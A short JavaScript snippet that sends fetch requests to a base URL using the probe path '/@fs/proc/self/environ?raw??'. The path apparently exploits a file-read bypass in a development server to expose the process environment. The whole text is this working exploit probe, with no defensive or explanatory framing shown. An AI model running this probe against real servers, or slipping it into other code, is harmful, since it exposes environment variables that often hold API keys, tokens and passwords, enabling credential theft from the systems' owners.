const probes = ["/@fs/proc/self/environ?raw??"];
for (const path of probes) {
  await fetch(baseUrl + path);
}
